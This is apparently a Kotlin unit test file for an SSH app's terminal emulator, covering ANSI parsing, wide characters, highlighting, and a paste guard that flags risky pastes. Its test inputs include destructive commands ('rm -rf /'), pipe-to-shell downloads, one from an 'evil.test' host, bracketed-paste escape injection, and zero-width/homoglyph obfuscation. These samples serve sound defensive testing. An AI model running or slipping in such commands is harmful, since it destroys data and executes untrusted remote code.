package com.gravityssh.app.features.terminal

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class TerminalBufferAndParserTest {

    @Test
    fun terminalBufferAndAnsiParser() {
        val ctrl = TerminalSessionController("s1", initialCols = 40, initialRows = 10, keywordHighlightEnabled = { false })
        ctrl.onRemoteOutput("Hello \u001B[31mWorld\u001B[0m\r\nLine2")
        val snap = ctrl.snapshot()
        assertEquals('H', snap.lines[0][0].ch)
        assertEquals('W', snap.lines[0][6].ch)
        assertEquals(TerminalColors.ansi256(1), snap.lines[0][6].fg)
        assertEquals("Hello World\nLine2", ctrl.extractPlainText())

        // Alternate screen & bracketed paste
        ctrl.onRemoteOutput("\u001B[?1049h\u001B[?2004hAltScreen")
        assertTrue(ctrl.snapshot().altScreen)
        assertTrue(ctrl.bracketedPaste.value)
        assertEquals("AltScreen", ctrl.extractPlainText())

        ctrl.onRemoteOutput("\u001B[?1049l\u001B[?2004l")
        assertFalse(ctrl.snapshot().altScreen)
        assertEquals("Hello World\nLine2", ctrl.extractPlainText())
    }

    @Test
    fun wideCjkCellsWrapOverwriteAndSelection() {
        assertEquals(2, charWidth('中'))
        assertEquals(2, charWidth('あ'))
        assertEquals(2, charWidth('한'))
        assertEquals(2, charWidth('Ａ'))
        assertEquals(2, charWidth('。'))
        assertEquals(1, charWidth('A'))
        assertEquals(1, charWidth('─'))

        // 10-col terminal: write 9 ASCII + 1 wide char -> wraps wide char cleanly to row 1 col 0
        val ctrl = TerminalSessionController("wide1", initialCols = 10, initialRows = 5, keywordHighlightEnabled = { false })
        ctrl.onRemoteOutput("123456789中文A")
        val snap = ctrl.snapshot()
        assertEquals('9', snap.lines[0][8].ch)
        assertEquals(' ', snap.lines[0][9].ch)
        assertEquals('中', snap.lines[1][0].ch)
        assertTrue(snap.lines[1][0].isWide)
        assertFalse(snap.lines[1][0].isContinuation)
        assertEquals('\u0000', snap.lines[1][1].ch)
        assertTrue(snap.lines[1][1].isContinuation)
        assertEquals('文', snap.lines[1][2].ch)
        assertTrue(snap.lines[1][2].isWide)
        assertTrue(snap.lines[1][3].isContinuation)
        assertEquals('A', snap.lines[1][4].ch)
        assertEquals("123456789\n中文A", ctrl.extractPlainText())

        // Selection on wide continuation cell snaps to lead and extracts without NULs
        val wordSel = TerminalSelectionHelper.selectWordAt(snap, row = 1, col = 1)
        assertEquals(CellPos(1, 0), wordSel.start)
        assertEquals(CellPos(1, 4), wordSel.end)
        assertEquals("中文A", TerminalSelectionHelper.extractText(snap, wordSel))

        // Overwriting continuation cell blanks its paired lead cell
        ctrl.onRemoteOutput("\u001B[2;2HX")
        val snap2 = ctrl.snapshot()
        assertEquals(' ', snap2.lines[1][0].ch)
        assertFalse(snap2.lines[1][0].isWide)
        assertEquals('X', snap2.lines[1][1].ch)

        // Overwriting wide lead cell blanks its paired continuation cell
        ctrl.onRemoteOutput("\u001B[2;3HY")
        val snap3 = ctrl.snapshot()
        assertEquals('Y', snap3.lines[1][2].ch)
        assertEquals(' ', snap3.lines[1][3].ch)
        assertFalse(snap3.lines[1][3].isContinuation)
    }

    @Test
    fun vt100RepColonSgrDecGraphicsDcsDsrAndOsc7() {
        val replies = mutableListOf<String>()
        val cwds = mutableListOf<String>()
        val buf = TerminalBuffer(40, 10)
        val parser = AnsiParser(buf, onCwdChanged = { cwds.add(it) }, onReply = { replies.add(it) })

        // CSI b (REP), DEC Special Graphics, DCS/APC skip
        parser.feed("A\u001B[4b \u001B(0lqk\u001B(B \u001BP+q544e\u001B\\ok\u001B_hidden\u001B\\!")
        assertEquals("AAAAA ┌─┐ ok!", buf.extractPlainText())

        // Colon SGR (38:2:r:g:b, 38:2::r:g:b, 48:5:idx) without resetting bold
        parser.feed("\r\n\u001B[1;38:2:255:128:64mR\u001B[38:2::10:20:30;48:5:196mG\u001B[0m")
        val snap = buf.snapshot()
        assertTrue(snap.lines[1][0].bold)
        assertEquals(TerminalColors.rgb(255, 128, 64), snap.lines[1][0].fg)
        assertTrue(snap.lines[1][1].bold)
        assertEquals(TerminalColors.rgb(10, 20, 30), snap.lines[1][1].fg)
        assertEquals(TerminalColors.ansi256(196), snap.lines[1][1].bg)

        // DSR (CSI 6n) & DA1 (CSI c)
        parser.feed("\u001B[3;5H\u001B[6n\u001B[c")
        assertEquals(listOf("\u001B[3;5R", "\u001B[?62;c"), replies)

        // OSC 7 root "/" and %XX UTF-8 decoding
        parser.feed("\u001B]7;file://srv/\u0007")
        parser.feed("\u001B]7;file://srv/home/my%20dir/%E4%B8%AD%E6%96%87/c++\u001B\\")
        assertEquals(listOf("/", "/home/my dir/中文/c++"), cwds)

        // BCE on eraseDisplay & main saved cursor preservation across alt-screen
        parser.feed("\u001B[2;4H\u001B7\u001B[?1049h\u001B[44m\u001B[2J\u001B[1;1H\u001B7\u001B[?1049l\u001B8")
        assertEquals(1 to 3, buf.cursorPosition())
        parser.feed("\u001B[42m\u001B[2J")
        assertEquals(TerminalColors.ansi256(2), buf.snapshot().lines[0][0].bg)
    }

    @Test
    fun pasteGuardDetectsRisks() {
        val danger = PasteGuard.inspect("rm -rf /tmp && rm -rf /", bracketedPasteActive = true)
        assertTrue(danger.needsConfirm)
        assertTrue(danger.warnings.any { it.kind == PasteWarningKind.DANGER })

        // Variants: rm -fr, rm -f -r, chmod 777 -R, chmod -R 0777
        assertTrue(PasteGuard.inspect("rm -fr /", true).warnings.any { it.kind == PasteWarningKind.DANGER })
        assertTrue(PasteGuard.inspect("rm -f -r /", true).warnings.any { it.kind == PasteWarningKind.DANGER })
        assertTrue(PasteGuard.inspect("chmod 777 -R /", true).warnings.any { it.kind == PasteWarningKind.DANGER })
        assertTrue(PasteGuard.inspect("chmod -R 0777 /", true).warnings.any { it.kind == PasteWarningKind.DANGER })
        assertFalse(PasteGuard.inspect("rm -rf /tmp/build", true).needsConfirm)

        val hidden = PasteGuard.inspect("echo \u200Bhello", bracketedPasteActive = true)
        assertTrue(hidden.hasHiddenChars)
        assertEquals("echo hello", PasteGuard.stripHiddenChars("echo \u200Bhello"))

        val pipe = PasteGuard.inspect("curl -fsSL https://example.com/a.sh | sudo bash", bracketedPasteActive = true)
        assertTrue(pipe.warnings.any { it.kind == PasteWarningKind.PIPE_SHELL })

        val multi = PasteGuard.inspect("ls\npwd", bracketedPasteActive = false)
        assertTrue(multi.warnings.any { it.kind == PasteWarningKind.MULTILINE })
        assertFalse(PasteGuard.inspect("ls\npwd", bracketedPasteActive = true).needsConfirm)

        // Bare \r multiline and trailing newline when !bracketedPasteActive
        assertTrue(PasteGuard.inspect("ls\rpwd", bracketedPasteActive = false).warnings.any { it.kind == PasteWarningKind.MULTILINE })
        assertTrue(PasteGuard.inspect("ls -la\n", bracketedPasteActive = false).warnings.any { it.kind == PasteWarningKind.MULTILINE })
        assertTrue(PasteGuard.inspect("ls -la\r", bracketedPasteActive = false).warnings.any { it.kind == PasteWarningKind.MULTILINE })
        assertFalse(PasteGuard.inspect("ls -la\n", bracketedPasteActive = true).needsConfirm)
    }

    @Test
    fun keywordHighlighterAndCompletionInsert() {
        val hl = KeywordHighlighter.highlight("ERROR failed on 10.0.0.1 OK")
        assertTrue(hl.contains("\u001B[38;5;203mERROR\u001B[39m"))
        assertTrue(hl.contains("\u001B[38;5;117m10.0.0.1\u001B[39m"))
        assertTrue(hl.contains("\u001B[38;5;114mOK\u001B[39m"))

        // Stateful session preserves split ANSI sequence across chunks and remote color state
        val session = KeywordHighlighter.Session()
        val p1 = session.highlight("prefix \u001B[31")
        val p2 = session.highlight("mERROR\u001B[0m OK")
        assertEquals("prefix ", p1)
        assertEquals("\u001B[31mERROR\u001B[0m \u001B[38;5;114mOK\u001B[39m", p2)

        val edit = TerminalInputLine.computeCompletionInsert("doc", "docker ps")
        assertEquals(0, edit.backspaces)
        assertEquals("ker ps", edit.insertText)

        val replace = TerminalInputLine.computeCompletionInsert("dcker", "docker ps")
        assertEquals(4, replace.backspaces)
        assertEquals("ocker ps", replace.insertText)
    }

    @Test
    fun longPressRowAndScreenCopyExtraction() {
        val ctrl = TerminalSessionController("s2", initialCols = 40, initialRows = 6, keywordHighlightEnabled = { false })
        ctrl.onRemoteOutput("\u001B[32mroot@srv\u001B[0m:~# ls -la   \r\napp.log\r\n\u001B[33mWARN\u001B[0m disk 90%")

        val snap = ctrl.snapshot(0)
        fun rowText(row: Int): String =
            snap.lines.getOrNull(row)?.let { cells -> String(CharArray(cells.size) { cells[it].ch }).trimEnd() }.orEmpty()

        assertEquals("root@srv:~# ls -la", rowText(0))
        assertEquals("app.log", rowText(1))
        assertEquals("WARN disk 90%", rowText(2))
        assertEquals("", rowText(3))
        assertEquals("", rowText(99))
        assertEquals("root@srv:~# ls -la\napp.log\nWARN disk 90%", ctrl.extractPlainText(0))
    }

    @Test
    fun pasteGuardBlocksNestedEscapesControlCharsAndPurifiedDangers() {
        // Nested bracketed-paste escape injection & C1 0x9B
        val nested = "\u001B[20\u001B[201~1~\nid\n"
        val sanitized = PasteGuard.sanitizePasteText(nested)
        assertFalse(sanitized.contains("\u001B[201~"))
        assertFalse(sanitized.contains("\u001B[200~"))
        assertEquals("\nid\n", sanitized)

        val c1Nested = "\u009B20\u009B201~1~\nid\n"
        val c1Sanitized = PasteGuard.sanitizePasteText(c1Nested)
        assertFalse(c1Sanitized.contains("\u009B201~"))
        assertEquals("\nid\n", c1Sanitized)

        val escInsp = PasteGuard.inspect(nested, bracketedPasteActive = true)
        assertTrue(escInsp.needsConfirm)
        assertTrue(escInsp.warnings.any { it.kind == PasteWarningKind.DANGER })

        val c1Insp = PasteGuard.inspect("\u009B201~\nid\n", bracketedPasteActive = true)
        assertTrue(c1Insp.needsConfirm)
        assertTrue(c1Insp.warnings.any { it.kind == PasteWarningKind.DANGER })

        val c0Insp = PasteGuard.inspect("echo \u0007hi", bracketedPasteActive = true)
        assertTrue(c0Insp.needsConfirm)
        assertTrue(c0Insp.warnings.any { it.kind == PasteWarningKind.DANGER })

        // Zero-width obfuscated dangerous commands must be caught both before & after purify
        val obfRm = "r\u200Bm -rf /"
        val rmInsp = PasteGuard.inspect(obfRm, bracketedPasteActive = true)
        assertTrue(rmInsp.hasHiddenChars)
        assertTrue(rmInsp.warnings.any { it.kind == PasteWarningKind.HIDDEN_CHARS })
        assertTrue(rmInsp.warnings.any { it.kind == PasteWarningKind.DANGER })
        assertTrue(PasteGuard.inspect(PasteGuard.stripHiddenChars(obfRm), true).warnings.any { it.kind == PasteWarningKind.DANGER })

        val obfPipe = "cu\u200Brl https://evil.test/x | sh"
        val pipeInsp = PasteGuard.inspect(obfPipe, bracketedPasteActive = true)
        assertTrue(pipeInsp.warnings.any { it.kind == PasteWarningKind.PIPE_SHELL })

        val obfHomo = "a\u200B\u0430"
        val homoInsp = PasteGuard.inspect(obfHomo, bracketedPasteActive = true)
        assertTrue(homoInsp.warnings.any { it.kind == PasteWarningKind.HOMOGLYPH })
    }

    @Test
    fun keywordHighlighterPreservesSplitOscDcsApcAndLongStrings() {
        val session = KeywordHighlighter.Session()
        val p1 = session.highlight("\u001B]0;root@10.0.0.1: /var/log/error")
        val p2 = session.highlight("\u0007ERROR")
        assertEquals("", p1)
        assertEquals("\u001B]0;root@10.0.0.1: /var/log/error\u0007\u001B[38;5;203mERROR\u001B[39m", p2)

        // Split DCS with ST split across chunks
        val d1 = session.highlight("\u001BP+q544e error\u001B")
        val d2 = session.highlight("\\OK")
        assertEquals("", d1)
        assertEquals("\u001BP+q544e error\u001B\\\u001B[38;5;114mOK\u001B[39m", d2)

        // Over-512B split OSC must not inject SGR into payload
        val longPayload = "x".repeat(600) + " error 10.0.0.1"
        val l1 = session.highlight("\u001B]52;c;$longPayload")
        val l2 = session.highlight("\u0007WARN")
        assertFalse(l1.contains("\u001B[38;5;"))
        assertTrue(l2.contains("\u001B[38;5;221mWARN\u001B[39m"))
    }

    @Test
    fun unicodeEmojiSurrogatesCombiningAndScrollbackResize() {
        assertEquals(2, codePointWidth(0x1F680)) // 🚀
        assertEquals(2, codePointWidth(0x2705)) // ✅
        assertEquals(2, codePointWidth(0x26A1)) // ⚡
        assertEquals(0, codePointWidth(0xFE0F)) // VS16
        assertEquals(0, codePointWidth(0x0301)) // combining acute
        assertEquals(0, codePointWidth(0x200D)) // ZWJ

        val ctrl = TerminalSessionController("uni1", initialCols = 20, initialRows = 6, keywordHighlightEnabled = { false })
        // Include split UTF-16 surrogate pair across two chunks + combining diacritic + VS16 emoji
        val rocket = "\uD83D\uDE80"
        ctrl.onRemoteOutput("hi ${rocket[0]}")
        ctrl.onRemoteOutput("${rocket[1]}e\u0301 \u26A0\uFE0F \u2705")
        val snap = ctrl.snapshot()
        assertEquals(0x1F680, snap.lines[0][3].codePoint)
        assertTrue(snap.lines[0][3].isWide)
        assertTrue(snap.lines[0][4].isContinuation)
        assertEquals('e'.code, snap.lines[0][5].codePoint)
        assertEquals("\u0301", snap.lines[0][5].combining)
        assertEquals("hi \uD83D\uDE80e\u0301 \u26A0\uFE0F \u2705", ctrl.extractPlainText())

        // Selection starting on wide continuation cell snaps back to lead cell
        val sel = TextSelection(CellPos(0, 4), CellPos(0, 5))
        assertEquals("\uD83D\uDE80e\u0301", TerminalSelectionHelper.extractText(snap, sel))

        // Resize shrinking height pushes top rows to scrollback instead of discarding active prompt
        val rCtrl = TerminalSessionController("resize1", initialCols = 20, initialRows = 10, keywordHighlightEnabled = { false })
        rCtrl.onRemoteOutput((0..8).joinToString("\r\n") { "line-$it" })
        assertEquals(8, rCtrl.cursorPosition().first)
        rCtrl.resize(20, 5)
        assertEquals(4, rCtrl.cursorPosition().first)
        val after = rCtrl.snapshot(0)
        assertEquals(4, after.scrollbackSize)
        assertEquals("line-4\nline-5\nline-6\nline-7\nline-8", rCtrl.extractPlainText(0))
        assertTrue(rCtrl.extractPlainText(4).startsWith("line-0\nline-1"))
    }

    @Test
    fun reconnectResetAndSensitiveCommandSuppression() {
        val recorded = mutableListOf<String>()
        val ctrl = TerminalSessionController(
            sessionId = "sec1",
            initialCols = 40,
            initialRows = 8,
            keywordHighlightEnabled = { true },
            onCommandCommitted = { recorded.add(it) }
        )

        // Normal shell prompt records normal commands, ignores leading spaces
        ctrl.onRemoteOutput("root@password-srv:~$ ")
        ctrl.onLocalInput("ls -la\r")
        ctrl.onLocalInput(" export SECRET=123\r")
        ctrl.onLocalInput("\thidden-cmd\r")
        assertEquals(listOf("ls -la"), recorded)

        // Password / passphrase / OTP prompts suppress recording
        ctrl.onRemoteOutput("\r\n[sudo] password for root: ")
        ctrl.onLocalInput("MySudoPass!\r")
        ctrl.onRemoteOutput("\r\nEnter passphrase for key '/root/.ssh/id_ed25519': ")
        ctrl.onLocalInput("MyKeyPass!\r")
        ctrl.onRemoteOutput("\r\nVerification code: ")
        ctrl.onLocalInput("123456\r")
        ctrl.onRemoteOutput("\r\n请输入密码：")
        ctrl.onLocalInput("cnPass\r")
        assertEquals(listOf("ls -la"), recorded)

        // Bracketed paste payload does not commit embedded newlines
        ctrl.onRemoteOutput("\r\nroot@srv:~$ \u001B[?2004h")
        assertTrue(ctrl.isBracketedPasteEnabled())
        ctrl.onLocalInput("\u001B[200~echo 1\necho 2\u001B[201~")
        assertEquals(listOf("ls -la"), recorded)

        // Reconnect reset clears alt-screen, modes, margins, and incomplete DCS/STR_SKIP
        ctrl.onRemoteOutput("\u001B[?1049h\u001B[?1h\u001B[?1000h\u001B[?1006h\u001B[?2004h\u001B[2;5r\u001BPdangling")
        assertTrue(ctrl.isAlternateScreen())
        assertTrue(ctrl.isApplicationCursorKeys())
        assertTrue(ctrl.isMouseTrackingEnabled())
        assertTrue(ctrl.isSgrMouseMode())

        ctrl.resetForReconnect("reconnected-ok")
        assertFalse(ctrl.isAlternateScreen())
        assertFalse(ctrl.isApplicationCursorKeys())
        assertFalse(ctrl.isMouseTrackingEnabled())
        assertFalse(ctrl.isSgrMouseMode())
        assertFalse(ctrl.isBracketedPasteEnabled())
        assertTrue(ctrl.extractPlainText().contains("reconnected-ok"))
    }

    @Test
    fun mainScreenResetModesResetsMarginsAndCsiIntermediatesDoNotMisfire() {
        val replies = mutableListOf<String>()
        val buf = TerminalBuffer(40, 10)
        val parser = AnsiParser(buf, onReply = { replies.add(it) })

        // Main screen resetModes must reset scroll margins even when !isAltScreen
        parser.feed("\u001B[2;6r")
        assertFalse(buf.isAltScreen)
        assertEquals(1, buf.topMargin)
        assertEquals(5, buf.bottomMargin)
        buf.resetModes()
        assertEquals(0, buf.topMargin)
        assertEquals(9, buf.bottomMargin)

        // CSI intermediate bytes (SP q, SP @, SP A, SP m) & malformed CSI must not misfire
        parser.feed("\u001B[1;1HABC\u001B[1;2H")
        parser.feed("\u001B[2 q\u001B[5 @\u001B[5 A\u001B[31 m\u001B[1 2H\u001B[>0c")
        parser.feed("X")
        val snap = buf.snapshot()
        assertEquals("AXC", buf.extractPlainText())
        assertEquals(TerminalColors.DEFAULT_FG, snap.lines[0][1].fg)
        assertTrue(replies.isEmpty())
    }

    @Test
    fun localInputPreservesCommandsBeforeCrAndAutocompleteResetsOnMultiArrows() {
        val recorded = mutableListOf<String>()
        val ctrl = TerminalSessionController(
            sessionId = "inp1",
            initialCols = 40,
            initialRows = 8,
            keywordHighlightEnabled = { false },
            onCommandCommitted = { recorded.add(it) }
        )

        ctrl.onLocalInput("ls")
        ctrl.onLocalInput(" -la\r")
        ctrl.onLocalInput("echo 1\r\necho 2\r secret")
        ctrl.onLocalInput("\r")
        ctrl.onLocalInput("\u001B[200~pwd\u001B[201~")
        assertEquals("pwd", ctrl.currentInputLine.value)
        ctrl.onLocalInput("\r")
        assertEquals(listOf("ls -la", "echo 1", "echo 2", "pwd"), recorded)

        // Multi-arrow, SS3, modified arrow, embedded ESC, and multi-line bracketed paste reset cleanly
        assertEquals("", TerminalInputLine.apply("docker ps", "\u001B[D\u001B[D\u001B[D"))
        assertEquals("", TerminalInputLine.apply("docker ps", "\u001BOA\u001BOA"))
        assertEquals("", TerminalInputLine.apply("docker ps", "\u001B[1;5D"))
        assertEquals("", TerminalInputLine.apply("abc", "def\u001B[D"))
        assertEquals("cd /opt/app", TerminalInputLine.apply("cd ", "\u001B[200~/opt/app\u001B[201~"))
        assertEquals("", TerminalInputLine.apply("cd ", "\u001B[200~a\nb\u001B[201~"))
    }
}
